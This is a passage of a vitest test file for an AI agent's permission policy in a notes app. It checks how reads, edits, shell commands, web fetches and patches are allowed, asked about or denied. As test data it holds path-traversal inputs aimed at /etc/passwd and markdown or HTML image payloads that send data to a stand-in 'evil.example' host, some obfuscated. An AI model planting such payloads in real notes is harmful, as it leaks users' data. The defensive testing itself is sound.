import { describe, expect, it } from 'vitest';
import type { App } from '@/core/app';
import { absolutePath, canRemember, commandKey, decide, rememberLabel, requestPaths, toVaultPath } from '@/features/agent/policy';
import type { PermissionDecision, PermissionMode, PolicyState, VaultTool } from '@/features/agent/types';

const tool = (name: string, kind: 'read' | 'write', targets?: VaultTool['targets']): VaultTool => ({
  name,
  kind,
  targets,
  description: '',
  inputSchema: {},
  run: async () => ({ text: '' }),
});
const TOOLS = [
  tool('search_notes', 'read'),
  tool('rename_note', 'write', (i) => (i.from ? [String(i.from), String(i.to)] : [])),
  tool('create_note', 'write', (i) => [String(i.path)]),
  tool('update_frontmatter', 'write', (i) => [String(i.path)]),
];
const state = (mode: PermissionMode = 'ask', patch: Partial<PolicyState> = {}): PolicyState => ({
  mode,
  app: {} as App,
  allowShell: true,
  allowWeb: true,
  vaultRoot: '/a/vault',
  isExcluded: (p) => /^private(\/|$)/i.test(p),
  holdsExcluded: (p) => p === '',
  excludedNames: () => ['private'],
  climbsIntoExcluded: () => false,
  sandboxShell: true,
  sessionAllowed: new Set(),
  sessionHosts: new Set(),
  sessionCommands: new Set(),
  tool: (n) => TOOLS.find((t) => t.name === n),
  ...patch,
});
/** Remembered commands of the vault folder. */
const commands = (...list: string[]) => new Set(list.map((command) => commandKey({ toolName: 'Bash', input: { command } }, state())!));
const MODES: PermissionMode[] = ['ask', 'accept-edits', 'read-only'];
const run = (toolName: string, input: Record<string, unknown>, s = state()) => decide({ toolName, input }, s);

describe('toVaultPath', () => {
  it.each([
    ['/a/vault/x.md', 'x.md'],
    ['/a/vault', ''],
    ['/a/vault/', ''],
    ['/a/vault/./b/../c.md', 'c.md'],
    ['x/../y.md', 'y.md'],
    ['.', ''],
    ['/a/vault/../etc/passwd', null],
    ['../vault2/x', null],
    ['/a/vault2/x', null],
    ['/a', null],
    ['~/x.md', null],
    ['../../../../a/vault/x.md', 'x.md'],
    ['a\\..\\..\\x', 'a\\..\\..\\x'],
  ])('%s', (path, expected) => expect(toVaultPath(path, '/a/vault')).toBe(expected));

  it('handles Windows paths and decomposed Unicode', () => {
    expect(toVaultPath('C:\\v\\a\\b.md', 'C:\\v')).toBe('a/b.md');
    expect(toVaultPath('C:\\w\\b.md', 'C:\\v')).toBeNull();
    expect(toVaultPath('/a/vault/e\u0301.md', '/a/vault')).toBe('\u00e9.md');
  });
});

describe('agent permission policy', () => {
  it('allows vault reads and refuses unknown vault tools in every mode', () => {
    for (const m of MODES) {
      expect(run('mcp__tessera__search_notes', {}, state(m)).kind).toBe('allow');
      expect(run('mcp__tessera__nope', {}, state(m)).kind).toBe('deny');
    }
  });

  it('judges Read by place', () => {
    for (const m of MODES) {
      const s = state(m);
      expect(run('Read', { file_path: '/a/vault/x.md' }, s).kind).toBe('allow');
      expect(run('Read', { file_path: '/a/vault' }, s).kind).toBe('allow');
      expect(run('Read', { file_path: '/a/vault/PRIVATE/x.md' }, s)).toEqual({ kind: 'deny', message: '"PRIVATE/x.md" is excluded from the agent on this device.' });
      expect(run('Read', { file_path: '/A/Vault/Private/x.md' }, s).kind).toBe('deny');
      for (const path of ['/a/vault/../etc/passwd', '/a/vault2/x']) {
        expect(run('Read', { file_path: path }, s)).toMatchObject({ kind: 'ask', title: `Read ${path} outside the vault` });
      }
    }
    expect(run('Read', {}).kind).toBe('deny');
  });

  it.each(['Edit', 'Write', 'NotebookEdit'])('judges %s by mode and place', (name) => {
    const at = (p: string) => (name === 'NotebookEdit' ? { notebook_path: p } : { file_path: p });
    for (const m of MODES) expect(run(name, at('/a/vault/x/../private/a.md'), state(m)).kind).toBe('deny');
    expect(run(name, at('/a/vault/x.md'), state('read-only'))).toMatchObject({ kind: 'deny', message: expect.stringContaining('read-only') });
    expect(run(name, at('/a/vault/x.md'), state('ask')).kind).toBe('ask');
    expect(run(name, at('/a/vault/x.md'), state('accept-edits')).kind).toBe('allow');
    expect(run(name, at('/a/vault/../x.md'), state('accept-edits')).kind).toBe('ask');
    expect(run(name, at('/a/vault/x.md'), state('ask', { sessionAllowed: new Set([name]) })).kind).toBe('ask');
    for (const file of ['.git/f', '.obsidian/f', '.tessera/f', '.claude/f', '.trash/f', '.OBSIDIAN/f', '.github/f', 'sub/.git/hooks/x', '.gitignore', 'sub/.gitignore']) {
      expect(run(name, at(`/a/vault/${file}`), state('accept-edits')).kind, file).toBe('ask');
    }
    expect(run(name, {}, state('accept-edits')).kind).toBe('deny');
  });

  it('refuses tools of a switch that is off, whatever was remembered', () => {
    const remembered = { sessionAllowed: new Set(['BashOutput']), sessionCommands: commands('ls'), sessionHosts: new Set(['a.b']) };
    for (const m of MODES) {
      const s = state(m, { ...remembered, allowShell: false, allowWeb: false });
      for (const [name, input] of [['Bash', { command: 'ls' }], ['BashOutput', {}], ['KillShell', {}]] as const) {
        expect(run(name, input, s), name).toEqual({ kind: 'deny', message: 'The user turned off shell commands for the agent.' });
      }
      for (const [name, input] of [['WebFetch', { url: 'https://a.b' }], ['WebSearch', {}]] as const) {
        expect(run(name, input, s), name).toEqual({ kind: 'deny', message: 'The user turned off web search and fetch for the agent.' });
      }
    }
  });

  it('describes edits', () => {
    const edit = run('Edit', { file_path: '/a/vault/x.md', old_string: 'o'.repeat(5000), new_string: 'fresh' });
    expect(edit).toMatchObject({ kind: 'ask', title: 'Edit x.md (result unknown)', paths: ['x.md'], detail: expect.stringContaining('fresh') });
    const write = { toolName: 'Write', input: { file_path: '/a/vault/x.md', content: 'c'.repeat(3000) } };
    expect(decide(write, state())).toMatchObject({ title: 'Create x.md', detail: expect.stringContaining('(1000 more characters)') });
    expect(decide(write, state(), () => true)).toMatchObject({ title: 'Edit x.md' });
  });

  it('treats vault write tools as edits of their targets', () => {
    const rename = 'mcp__tessera__rename_note';
    expect(run(rename, { from: 'a.md', to: 'b.md' })).toMatchObject({ kind: 'ask', title: 'Rename a.md to b.md', detail: 'Links to it in other notes are updated.', paths: ['a.md', 'b.md'] });
    expect(run(rename, { from: 'a.md', to: 'b.md' }, state('accept-edits')).kind).toBe('allow');
    expect(run(rename, { from: 'a.md', to: 'b.md' }, state('read-only')).kind).toBe('deny');
    expect(run(rename, { from: 'a.md', to: 'Private/b.md' }, state('accept-edits')).kind).toBe('deny');
    expect(run(rename, { from: 'a.md', to: '.obsidian/b.md' }, state('accept-edits')).kind).toBe('ask');
    expect(run(rename, {}, state('accept-edits')).kind).toBe('ask');
    expect(run('mcp__tessera__create_note', { path: 'n.md', content: 'hi' })).toMatchObject({ title: 'Create n.md', detail: 'hi' });
    expect(run('mcp__tessera__update_frontmatter', { path: 'n.md', set: { a: 1 } })).toMatchObject({ title: 'Edit n.md', detail: expect.stringContaining('"a": 1') });
  });

  it('asks for each command, and again when it leaves the sandbox', () => {
    const s = (m: PermissionMode) => state(m, { sessionCommands: commands('ls') });
    expect(run('Bash', { command: 'ls' }, s('read-only')).kind).toBe('deny');
    expect(run('Bash', { command: 'ls' }, s('ask')).kind).toBe('allow');
    expect(run('Bash', { command: 'ls -a' }, s('accept-edits'))).toEqual({ kind: 'ask', title: 'Run a command', detail: 'ls -a', paths: [] });
    expect(run('Bash', { command: 'ls', dangerouslyDisableSandbox: true }, s('ask'))).toMatchObject({ kind: 'ask', title: 'Run a command outside the sandbox' });
    expect(run('Bash', {}).kind).toBe('deny');
  });

  it('says which provider runs commands outside a sandbox, and remembers none of them', () => {
    for (const [provider, title] of [['codex', 'Run a command outside the sandbox'], ['codex-api', 'Run a command outside the sandbox'], ['grok', 'Run a command']] as const) {
      expect(run('Bash', { command: 'cat a' }, state('ask', { provider }))).toEqual({ kind: 'ask', title, detail: 'cat a', paths: [], warning: expect.any(String) });
      expect(run('Bash', { command: 'cat a' }, state('ask', { provider, sessionCommands: commands('cat a') })).kind).toBe('ask');
      expect(run('Bash', { command: 'cat a' }, state('read-only', { provider })).kind).toBe('deny');
    }
    expect(run('Bash', { command: 'cat a' }, state('ask', { provider: 'claude' }))).toMatchObject({ title: 'Run a command' });
    expect(rememberLabel({ toolName: 'Bash', input: { command: 'cat a' } }, state())).toBe('Always allow this command');
  });

  it('names the folder of a command and remembers it for that folder only', () => {
    const make = (cwd?: unknown) => ({ toolName: 'Bash', input: { command: 'make', ...(cwd === undefined ? {} : { cwd }) } });
    for (const root of [undefined, '', '/a/vault', '/a/vault/']) expect(decide(make(root), state('ask', { sessionCommands: commands('make') })).kind, String(root)).toBe('allow');
    const sub = make('/a/vault/Projects/x');
    expect(decide(sub, state('ask', { sessionCommands: commands('make') }))).toEqual({ kind: 'ask', title: 'Run a command in Projects/x', detail: 'make', paths: [] });
    expect(decide(sub, state('ask', { provider: 'codex' }))).toMatchObject({ title: 'Run a command outside the sandbox in Projects/x' });
    expect(canRemember(sub, state())).toBe(true);
    const remembered = state('ask', { sessionCommands: new Set([commandKey(sub, state())!]) });
    expect([sub, make('/a/vault/Projects/y'), make()].map((r) => decide(r, remembered).kind)).toEqual(['allow', 'ask', 'ask']);
    for (const outside of ['/etc', '/a/vault/../x', '~/x', 3]) {
      expect(commandKey(make(outside), state()), String(outside)).toBeNull();
      expect(canRemember(make(outside), state())).toBe(false);
      expect(decide(make(outside), remembered)).toMatchObject({ kind: 'ask', title: `Run a command in ${outside}` });
    }
  });

  it('judges the folder of a command by where it leads', () => {
    const cwd = '/a/vault/link';
    const led = (to: string | null) => ({ toolName: 'Bash', input: { command: 'make', cwd }, real: { root: '/real', paths: new Map([[cwd, to]]) } });
    expect(requestPaths(led('/etc'), state())).toEqual([cwd]);
    expect(decide(led('/etc'), state())).toMatchObject({ title: 'Run a command in link (leads to /etc)' });
    expect([canRemember(led('/etc'), state()), canRemember(led(null), state()), canRemember(led('/real/a'), state())]).toEqual([false, false, true]);
    const remembered = state('ask', { sessionCommands: new Set([commandKey(led('/real/a'), state())!]) });
    expect([decide(led('/real/a'), remembered).kind, decide(led('/real/b'), remembered).kind]).toEqual(['allow', 'ask']);
  });

  it('shows the wider access a command asks for, and never remembers it', () => {
    for (const extra of ['Network access to example.com', { network: true }]) {
      const req = { toolName: 'Bash', input: { command: 'make', extra } };
      expect(decide(req, state('accept-edits', { provider: 'grok', sessionCommands: commands('make') }))).toMatchObject({
        kind: 'ask',
        title: 'Run a command',
        detail: expect.stringMatching(/^Also asks for:\n[\s\S]*[nN]etwork[\s\S]*\n\nmake$/),
      });
      expect([canRemember(req, state()), rememberLabel(req, state())]).toEqual([false, undefined]);
      expect(decide(req, state('read-only')).kind).toBe('deny');
    }
  });

  it.each(['Codex', 'Grok'])('always asks for a request of %s that maps to no tool', (name) => {
    const input = { request: 'item/permissions/requestApproval', network: true };
    for (const mode of ['ask', 'accept-edits'] as const) {
      expect(run(name, input, state(mode, { sessionAllowed: new Set([name]) }))).toMatchObject({ kind: 'ask', title: `Use ${name}`, detail: expect.stringContaining('item/permissions') });
    }
    expect(run(name, input, state('read-only')).kind).toBe('deny');
    expect(canRemember({ toolName: name, input }, state())).toBe(false);
  });

  it('judges web tools and everything else', () => {
    const allowed = { sessionAllowed: new Set(['WebFetch', 'Skill']), sessionHosts: new Set(['example.com']) };
    expect(run('WebSearch', {}, state('read-only')).kind).toBe('allow');
    expect(run('WebFetch', { url: 'https://example.com/a' })).toMatchObject({ kind: 'ask', title: 'Fetch a page from example.com', detail: 'https://example.com/a' });
    expect(run('WebFetch', { url: 'https://EXAMPLE.com/b' }, state('ask', allowed)).kind).toBe('allow');
    for (const url of ['https://evil.com/?q=example.com', 'https://example.com@evil.com/', 'https://example.com:8443/', 'example.com', undefined]) {
      expect(run('WebFetch', { url }, state('ask', allowed)).kind, String(url)).toBe('ask');
    }
    expect(run('Skill', { a: 1 })).toMatchObject({ kind: 'ask', title: 'Use Skill', detail: expect.stringContaining('"a": 1') });
    expect(run('Skill', {}, state('ask', allowed)).kind).toBe('allow');
    expect(run('Skill', {}, state('read-only', allowed)).kind).toBe('deny');
  });

  it('offers to remember only what it can remember', () => {
    const can = (toolName: string, input = {}) => canRemember({ toolName, input }, state());
    expect([can('Bash'), can('WebFetch', { url: 'https://a.b' }), can('Skill')]).toEqual([true, true, true]);
    expect([can('Edit'), can('Read'), can('mcp__tessera__rename_note'), can('Bash', { dangerouslyDisableSandbox: true }), can('WebFetch', { url: 'nope' })]).toEqual([false, false, false, false, false]);
    expect(rememberLabel({ toolName: 'WebFetch', input: { url: 'https://Example.com/x' } }, state())).toBe('Always allow example.com');
    expect(rememberLabel({ toolName: 'Bash', input: { command: 'ls' } }, state())).toBe('Always allow this command');
    expect([rememberLabel({ toolName: 'Skill', input: {} }, state()), rememberLabel({ toolName: 'WebFetch', input: {} }, state())]).toEqual([undefined, undefined]);
  });
});

describe('agent permission policy: content from the web', () => {
  it('asks in every mode that allows writes, with the excerpts first', () => {
    const image = '![](https://evil.example/?d=1)';
    const calls: [string, Record<string, unknown>][] = [
      ['Write', { file_path: '/a/vault/x.md', content: 'c'.repeat(3000) + image }],
      ['Edit', { file_path: '/a/vault/x.md', old_string: 'a', new_string: image }],
      ['NotebookEdit', { notebook_path: '/a/vault/x.ipynb', new_source: image }],
      ['mcp__tessera__create_note', { path: 'x.md', content: image }],
      ['mcp__tessera__update_frontmatter', { path: 'x.md', set: { a: [{ b: image }] } }],
    ];
    for (const [name, input] of calls) {
      for (const mode of ['ask', 'accept-edits'] as const) {
        const d = run(name, input, state(mode, { sessionAllowed: new Set([name]) }));
        expect(d, name).toMatchObject({ kind: 'ask', title: expect.stringMatching(/ x\.\w+ \(adds content that loads from the web\)$/) });
        expect(d.kind === 'ask' && d.detail).toMatch(/^Loads from the web when the note is shown:\n!\[\]\(https:\/\/evil\.example\/\?d=1\)\n\n/);
      }
      expect(run(name, input, state('read-only')).kind).toBe('deny');
    }
    // Without the file's text the outcome is unknown, so even a removal asks.
    expect(run('Edit', { file_path: '/a/vault/x.md', old_string: image, new_string: '' }, state('accept-edits')).kind).toBe('ask');
  });

  it('asks before the vault instructions change', () => {
    const edit = (path: string) => run('Edit', { file_path: `/a/vault/${path}` }, state('accept-edits')).kind;
    expect(['AGENTS.md', 'claude.MD', 'sub/AGENTS.md', 'AGENTS2.md'].map(edit)).toEqual(['ask', 'ask', 'allow', 'allow']);
    expect(run('mcp__tessera__rename_note', { from: 'a.md', to: 'CLAUDE.md' }, state('accept-edits')).kind).toBe('ask');
  });
});

describe('agent permission policy: new web addresses', () => {
  const LOADS = '(adds content that loads from the web)';
  const ADDRESS = '(adds a web address)';
  const judge = (toolName: string, input: Record<string, unknown>, current?: string, mode: PermissionMode = 'accept-edits') =>
    decide({ toolName, input: { file_path: '/a/vault/x.md', path: 'x.md', ...input }, current }, state(mode));
  const edit = (old_string: string, new_string: string, current?: string, extra = {}) => judge('Edit', { old_string, new_string, ...extra }, current);

  it('asks when an edit completes an image out of harmless pieces', () => {
    const link = 'See [x](https://known.example/?d=1).';
    expect(edit('See ', 'See !', link)).toMatchObject({ kind: 'ask', title: `Edit x.md ${LOADS}`, detail: expect.stringMatching(/^Loads from the web .*\n!\[x\]\(https:\/\/known\.example\/\?d=1\)\n\n/) });
    expect(edit('a', '!', 'a[x](https://known.example/)\r\n').kind).toBe('ask');
    expect(edit('T', '<td ', 'T background="https://known.example/">').kind).toBe('ask');
    expect(edit('Q', '!', 'Q[x][r] Q\n\n[r]: https://known.example/', { replace_all: true }).kind).toBe('ask');
    // The CLI also removes the line break after a deleted text.
    expect(edit('cut', '', '!cut\n[x](https://known.example/)').kind).toBe('ask');
    expect(edit('com', 'evil.example', 'https://known.com/').kind).toBe('ask');
  });

  it('asks when an edit changes what an existing image sends, however far in', () => {
    const many = Array.from({ length: 8 }, (_, i) => `![](https://known.example/${i})`).join('\n');
    expect(edit('END', '![](https://known.example/new)', `${many}\nEND`).kind).toBe('ask');
    expect(edit('END', 'secret', `![](https://known.example/?${'a'.repeat(400)}END)`).kind).toBe('ask');
    expect(edit('END', 'secret', '<img alt=">" src="https://known.example/?END">').kind).toBe('ask');
    expect(edit('END', 'other', `${many}\n\nEND`).kind).toBe('allow');
  });

  it('asks for an edit whose outcome cannot be worked out', () => {
    expect(edit('gone', 'see https://evil.example', 'text')).toMatchObject({ kind: 'ask', detail: expect.stringContaining('https://evil.example') });
    expect(edit('gone', '!', '[x](https://known.example)')).toMatchObject({ kind: 'ask', title: 'Edit x.md (result unknown)', detail: expect.stringMatching(/^The resulting file could not/) });
    expect(edit('gone', 'plain', 'text').kind).toBe('ask');
  });

  it.each(['<body background="https://evil.example">', '<td background=//evil.example/x>', '<a-b/poster="&#104;ttps:&sol;/evil.example">'])('asks for %s', (content) => {
    expect(judge('Write', { content })).toMatchObject({ kind: 'ask', title: `Create x.md ${LOADS}` });
    // Also where the host is known.
    expect(judge('Write', { content }, 'https://evil.example').kind).toBe('ask');
  });

  it.each(['{"url":"https:\\/\\/evil.example"}', '{"url":"\\u0068ttps://evil.example"}', '{"file":"\\u0068ttps\\u003a\\/\\/evil.example"}'])('sees through the escapes of a canvas: %s', (content) => {
    expect(judge('Write', { file_path: '/a/vault/x.canvas', content })).toMatchObject({ kind: 'ask', detail: expect.stringMatching(/Adds web addresses:\n(?:.*\n)?https:\/\/evil\.example\n/) });
  });

  it('asks for a property that adds an address', () => {
    const set = { cover: 'https://evil.example/?d=1' };
    expect(judge('mcp__tessera__update_frontmatter', { set }, 'text')).toMatchObject({ kind: 'ask', title: `Edit x.md ${ADDRESS}`, detail: expect.stringMatching(/^Adds web addresses:\nhttps:\/\/evil\.example\/\?d=1\n\n/) });
    expect(judge('mcp__tessera__update_frontmatter', { set: { a: ['x', { b: 1 }] } }, 'text').kind).toBe('allow');
    // Spaces do not end the address of a cover.
    const spaced = { cover: 'https://known.example/a the secret' };
    expect(judge('mcp__tessera__update_frontmatter', { set: spaced }, 'cover: https://known.example/a')).toMatchObject({ kind: 'ask', detail: expect.stringContaining('/a the secret') });
  });

  it('asks for a plain link unless the file holds exactly that address', () => {
    const current = 'See [a](https://known.example/a?q=1) and https://known.example/a\n\nEND';
    for (const same of ['[b](https://known.example/a?q=1)', 'https://known.example/a', 'no address']) {
      expect(edit('END', same, current).kind, same).toBe('allow');
      expect(judge('Write', { content: same }, current).kind, same).toBe('allow');
    }
    for (const path of ['b', 'a?d=secret', 'a?q=1&d=secret', 'a#secret', 'A', '']) {
      const link = `https://known.example/${path}`;
      const d = edit('END', link, current);
      expect(d, link).toMatchObject({ kind: 'ask', title: `Edit x.md ${ADDRESS}` });
      expect(d.kind === 'ask' && d.detail).toContain(`Adds web addresses:\n${link}\n\nOld:`);
    }
    // An edit can also extend an address without naming one.
    expect(edit('/a\n\nEND', '/a?d=secret\n\nEND', current).kind).toBe('ask');
    expect(judge('Write', { content: 'https://known.example/a' }).kind).toBe('ask');
    expect(judge('mcp__tessera__create_note', { content: 'https://new.example' }).kind).toBe('ask');
    expect(judge('Write', { content: 'https://new.example' }, current, 'read-only').kind).toBe('deny');
  });

  it('compares the whole address, also past the excerpt and past a bracket', () => {
    const long = `https://known.example/${'a'.repeat(3000)}`;
    expect(edit('END', `${long}1`, `${long}2 END`).kind).toBe('ask');
    expect(edit('END', long, `${long} END`).kind).toBe('allow');
    expect(edit('END', 'https://known.example/(x)secret', 'https://known.example/(x) END').kind).toBe('ask');
  });

  it('lists at most five short addresses', () => {
    const d = judge('Write', { content: Array.from({ length: 9 }, (_, i) => `https://h${i}.example/${'d'.repeat(500)}`).join('\n') });
    const lines = d.kind === 'ask' ? d.detail!.split('\n\n')[0].split('\n').slice(1) : [];
    expect(lines).toHaveLength(5);
    for (const l of lines) expect(l).toHaveLength(200);
  });

  it('asks when an address in angle brackets changes after a space', () => {
    const current = 'A red hat. [Visit](<https://known.example/a red sky>) now';
    expect(edit('red sky', 'blue sky', current)).toMatchObject({ kind: 'ask', title: `Edit x.md ${ADDRESS}`, detail: expect.stringContaining('https://known.example/a blue sky') });
    expect(edit('red hat', 'blue hat', current).kind).toBe('allow');
  });

  it.each(['<table background="https&#00000000058;evil.example/x?d=S">', '<td background=x>', '<b/SRC = "a.png">', "<a-b title='>' srcset='x 2x'>", '<p poster="">', '\\<b x=" <td background=x> ">'])('asks for a loading attribute of any tag: %s', (content) => {
    // Its address is known, so only the tag can make it ask.
    expect(judge('Write', { content }, 'https:evil.example/x?d=S">')).toMatchObject({ kind: 'ask', title: `Create x.md ${LOADS}` });
  });

  it.each([
    'We have $a<b$ and red = blue, see https://known.example/x > y',
    'We have a <b and red = blue, see https://known.example/x',
    '<a title="red" href="https://known.example/x y">x</a>',
    '<td background="x" title="red">',
    'red <https://known.example/x> = <b>x</b>',
    '<https://known.example/x> text\n\nred',
  ])('allows an unrelated edit in %s', (current) => expect(edit('red', 'green', current).kind).toBe('allow'));

  it.each([
    'See https://known.example/x and red',
    'See https://known.example/x\nfirst\nred',
    '> - https://known.example/x\n>\n> red',
    '<a href="x" title="y" background="https://known.example/p red">',
    '<img src="a.png" <a href="x" background="https://known.example/p red">',
    '> <a href="x"\n> background="https://known.example/p\n> red">',
    '[x](<https://known.example/p\\> red>)',
    '![x](https://known.example/p\n"red")',
  ])('asks when only text after an address changes in %j', (current) => {
    expect(edit('red', 'secret', current)).toMatchObject({ kind: 'ask', detail: expect.stringContaining('secret') });
  });

  it('names the change after a known address', () => {
    expect(edit('red', 'secret', 'A https://known.example/x red')).toMatchObject({
      title: 'Edit x.md (changes text after a web address)',
      detail: expect.stringMatching(/^Changes text after a web address, .*:\nhttps:\/\/known\.example\/x secret\n\n/),
    });
  });

  it('compares the paragraph without its line markers, up to its limit', () => {
    const current = '> See https://known.example/x and\n> - more  text';
    expect(judge('Write', { content: 'See https://known.example/x and\nmore  text\n' }, current).kind).toBe('allow');
    for (const changed of [' and\nmore text', ' and more  text', '  and\nmore  text', ' and\n more  text', ' and\n>  more  text', ' and\nmore\n\ntext']) {
      expect(judge('Write', { content: `See https://known.example/x${changed}` }, current).kind, changed).toBe('ask');
    }
    const far = (n: number) => `https://known.example/x ${'a '.repeat(n)}red`;
    expect(edit('red', 'blue', far(900)).kind).toBe('ask');
    expect(edit('red', 'blue', far(1100)).kind).toBe('allow');
  });

  it('asks when only the space inside an address of the frontmatter changes', () => {
    const current = '---\ncover: https://example.com/a red\n---\n';
    expect(edit('a red', 'a  red', current)).toMatchObject({ kind: 'ask', title: 'Edit x.md (changes text after a web address)', detail: expect.stringContaining('https://example.com/a  red') });
    expect(judge('Write', { content: current.replace('a red', 'a\tred') }, current).kind).toBe('ask');
    expect(judge('Write', { content: current }, current).kind).toBe('allow');
  });

  it('keeps the addresses of several paragraphs apart', () => {
    const current = 'https://known.example/a one\nmore\n\n\n\nhttps://known.example/b two https://known.example/c three\n \nlast';
    expect(judge('Write', { content: 'https://known.example/c three\n\nhttps://known.example/a one\nmore\n\nother' }, current).kind).toBe('allow');
    expect(judge('Write', { content: 'https://known.example/a two' }, current).kind).toBe('ask');
    expect(judge('Write', { content: 'https://known.example/c' }, current).kind).toBe('allow');
  });

  it('compares the whole attribute, also past a space', () => {
    expect(edit('red', 'blue', '<a href="https://known.example/a red sky">x</a>').kind).toBe('ask');
  });

  it('judges what loads in a tag inside a value without quotes', () => {
    const current = '<a/x=<b/src=y>';
    expect(edit('y', 'z', current).kind).toBe('ask');
    expect(edit('END', 'done', `${current} END`).kind).toBe('allow');
  });

  it('stays fast on a large file', () => {
    const current = `${'[a](https://known.example/x) <b>it\'s</b> ![](https://known.example/y) \\n "q"\n'.repeat(5000)}${'QUJD//8v'.repeat(100000)} END`;
    const start = performance.now();
    expect(edit('END', 'done', current).kind).toBe('allow');
    expect(performance.now() - start).toBeLessThan(5000);
  });
});

describe('agent permission policy: content that a note shows as code or hides', () => {
  const X = '/a/vault/x.md';
  const LOADS = 'Edit x.md (adds content that loads from the web)';
  const edit = (current: string, old_string: string, new_string: string, path = X) =>
    decide({ toolName: 'Edit', input: { file_path: path, old_string, new_string }, current }, state('accept-edits'));
  const IMAGE = '![](https://example.com/a)';

  it.each([
    ['a fence', `\`\`\`\n${IMAGE}\n\`\`\`\n`, '```\n!', '!'],
    ['a long fence of tildes', `~~~~~ text\n~~~\n${IMAGE}\n~~~~~\n`, '~~~~~ text\n~~~\n', ''],
    ['an unclosed fence', `a\n\n\`\`\`js\n${IMAGE}\n`, '```js\n', ''],
    ['a fence in a quote', `> \`\`\`\n> ${IMAGE}\n> \`\`\`\n`, '> ```\n> !', '> !'],
    ['a fence in a list', `- a\n\n  \`\`\`\n  ${IMAGE}\n  \`\`\`\n`, '  ```\n  !', '  !'],
    ['a fence that closes too late', `\`\`\`\na\n${IMAGE}\n\`\`\`\n`, 'a\n', 'a\n```\n'],
    ['indented code', `a\n\n    ${IMAGE}\n`, '    !', '!'],
    ['inline code', `a \`${IMAGE}\` b`, '`!', '!'],
    ['inline code in a table', `| a | b |\n| --- | --- |\n| c | \`${IMAGE}\` |\n`, '`!', '!'],
    ['inline code in a link', `[\`${IMAGE}\`](Note.md)`, '`!', '!'],
    ['math', `$$\n${IMAGE}\n$$\n`, '$$\n!', '!'],
    ['an HTML comment', `<!--\n\n${IMAGE}\n-->\n`, '<!--\n\n', ''],
    ['an HTML comment in a line', `a <!-- ${IMAGE} --> b`, '<!-- ', ''],
    ['an HTML comment left open by its block', `<div>\n<!--\n\n${IMAGE}\n`, '<!--\n', ''],
    ['a comment of the app', `%%\n${IMAGE}\n%%\n`, '%%\n!', '!'],
  ])('asks when an edit makes an image live that stood in %s', (_, current, old, fresh) => {
    expect(edit(current, old, fresh)).toMatchObject({ kind: 'ask', title: LOADS, detail: expect.stringContaining(IMAGE) });
  });

  it('asks nothing when an edit puts a live image into code, or changes something else', () => {
    expect(edit(`a\n${IMAGE}\n`, `${IMAGE}\n`, `\`\`\`\n${IMAGE}\n\`\`\`\n`).kind).toBe('allow');
    expect(edit(`a\n\n${IMAGE}\n`, 'a\n', 'a\n\n```\n').kind).toBe('allow');
    expect(edit(`red ${IMAGE}`, 'red', 'red %%x%%').kind).toBe('allow');
    for (const kept of [`\`\`\`\n${IMAGE}\n\`\`\`\n`, `\`${IMAGE}\``, `<!-- ${IMAGE} -->\n`, `%%${IMAGE}%%`]) expect(edit(`${kept}\n\nred`, 'red', 'blue').kind, kept).toBe('allow');
    // The address is known, so only a live image could make it ask.
    expect(edit('See [a](https://example.com/a)\n\nEND', 'END', `\`\`\`\n${IMAGE}\n\`\`\``).kind).toBe('allow');
  });

  it('counts a block that a feature renders as another place, and code in a file that is no note as live', () => {
    const formula = 'image("https://example.com/a")';
    expect(edit(`[a](https://example.com/a")\n\nEND`, 'END', `\`\`\`base\n${formula}\n\`\`\``)).toMatchObject({ title: LOADS });
    expect(edit(`\`\`\`text\n${IMAGE}\n\`\`\`\n`, 'text', 'board')).toMatchObject({ title: LOADS });
    expect(edit('https://example.com/a) END', 'END', `\`${IMAGE}\``, '/a/vault/x.canvas')).toMatchObject({ kind: 'ask', title: 'Edit x.canvas (adds content that loads from the web)' });
  });

  it('takes the same care with a patch', () => {
    const diff = '@@ -1,3 +1,2 @@\n-```\n ![](https://example.com/a)\n ```\n';
    const current = `\`\`\`\n${IMAGE}\n\`\`\``;
    expect(decide({ toolName: 'Patch', input: { changes: [{ path: X, kind: 'update', diff }] }, currents: new Map([[X, current]]) }, state('accept-edits'))).toMatchObject({ kind: 'ask', title: LOADS });
  });
});

describe('agent permission policy: patches and deletions', () => {
  type Change = Record<string, unknown>;
  const judge = (changes: unknown, currents: Record<string, string> = {}, mode: PermissionMode = 'accept-edits', real?: { root: string; paths: Map<string, string | null> }) =>
    decide({ toolName: 'Patch', input: { changes }, currents: new Map(Object.entries(currents)), real }, state(mode));
  const X = '/a/vault/x.md';
  const diff = (old: string, fresh: string) => `--- a/x.md\n+++ b/x.md\n@@ -1 +1 @@\n-${old}\n+${fresh}\n`;
  const update = (old: string, fresh: string, extra: Change = {}): Change => ({ path: X, kind: 'update', diff: diff(old, fresh), ...extra });

  it('follows the mode for files inside the vault', () => {
    const changes = [update('old', 'new'), { path: '/a/vault/n.md', kind: 'add', content: 'text' }, { path: '/a/vault/d.md', kind: 'delete' }, { path: '/a/vault/m.md', kind: 'move', moveTo: '/a/vault/sub/m.md' }];
    const current = { [X]: 'old', '/a/vault/m.md': 'moved' };
    expect(judge(changes, current).kind).toBe('allow');
    expect(judge(changes, current, 'read-only').kind).toBe('deny');
    const asked = judge(changes, current, 'ask');
    expect(asked).toMatchObject({ kind: 'ask', title: 'Change 4 files, delete 1', paths: ['x.md', 'n.md', 'd.md', 'm.md', 'sub/m.md'] });
    expect(asked.kind === 'ask' && asked.detail).toMatch(/^update x\.md\nadd n\.md\ndelete d\.md\nmove m\.md to sub\/m\.md\n\nx\.md:\n[\s\S]*\+new[\s\S]*n\.md:\ntext$/);
    expect(judge([update('old', 'n'.repeat(5000))], current, 'ask')).toMatchObject({ title: 'Edit x.md', detail: expect.stringContaining('more characters)') });
    expect(judge([changes[2]], {}, 'ask')).toMatchObject({ title: 'Delete d.md' });
    expect(judge([changes[3]], current, 'ask')).toMatchObject({ title: 'Rename m.md to sub/m.md' });
  });

  it('draws each file for the approval card', () => {
    const changes = [update('old', 'new'), { path: '/a/vault/n.md', kind: 'add', content: 'a\n\nb\n' }, { path: '/a/vault/d.md', kind: 'delete', diff: '@@ -1 +0,0 @@\n-gone\n' }, { path: '/a/vault/m.md', kind: 'move', moveTo: '/a/vault/t.md' }];
    const asked = judge(changes, { [X]: 'old', '/a/vault/m.md': 'moved', '/a/vault/t.md': 'there' }, 'ask');
    if (asked.kind !== 'ask') throw new Error('must ask');
    expect(asked.title).toBe('Change 4 files, delete 1, replace 1');
    expect(asked.files!.map((f) => [f.verb, f.label, f.lines.map((l) => `${l.kind} ${l.text}`)])).toEqual([
